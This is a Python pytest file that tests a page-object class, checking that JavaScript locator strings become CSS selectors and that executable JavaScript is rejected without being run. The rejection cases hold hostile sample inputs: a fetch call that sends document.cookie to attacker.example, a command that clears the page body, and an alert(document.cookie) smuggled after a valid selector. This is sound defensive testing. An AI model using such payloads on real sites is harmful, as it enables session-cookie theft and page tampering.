"""Unit tests for BasePage locator parsing."""

from __future__ import annotations

from unittest.mock import Mock

import pytest

from pages.base_page import BasePage, LocatorToken


@pytest.mark.parametrize(
    ("expression", "expected_selector"),
    [
        ("document.querySelector('button[data-action=\"login\"]')", 'button[data-action="login"]'),
        ('document.querySelector("#login-button");', "#login-button"),
        ("document.querySelectorAll('.primary-action')[0]", ".primary-action"),
        ("document.querySelectorAll(  \"input[name='email']\"  )[ 0 ];", "input[name='email']"),
    ],
)
def test_js_query_selector_locators_are_converted_to_css_without_evaluation(
    expression: str,
    expected_selector: str,
) -> None:
    page = Mock()

    token = BasePage(page)._materialize_js_hook_if_needed(LocatorToken(strategy="js", value=expression))

    assert token == LocatorToken(strategy="css", value=expected_selector)
    page.evaluate.assert_not_called()


@pytest.mark.parametrize(
    "expression",
    [
        "document.body.innerHTML = ''",
        "fetch('https://attacker.example/steal?cookie=' + document.cookie)",
        "document.querySelector('#login'); alert(document.cookie)",
        "document.querySelectorAll('.primary-action')",
    ],
)
def test_js_locators_reject_executable_javascript_without_evaluation(expression: str) -> None:
    page = Mock()

    with pytest.raises(ValueError, match="JS locator supports only"):
        BasePage(page)._materialize_js_hook_if_needed(LocatorToken(strategy="js", value=expression))

    page.evaluate.assert_not_called()
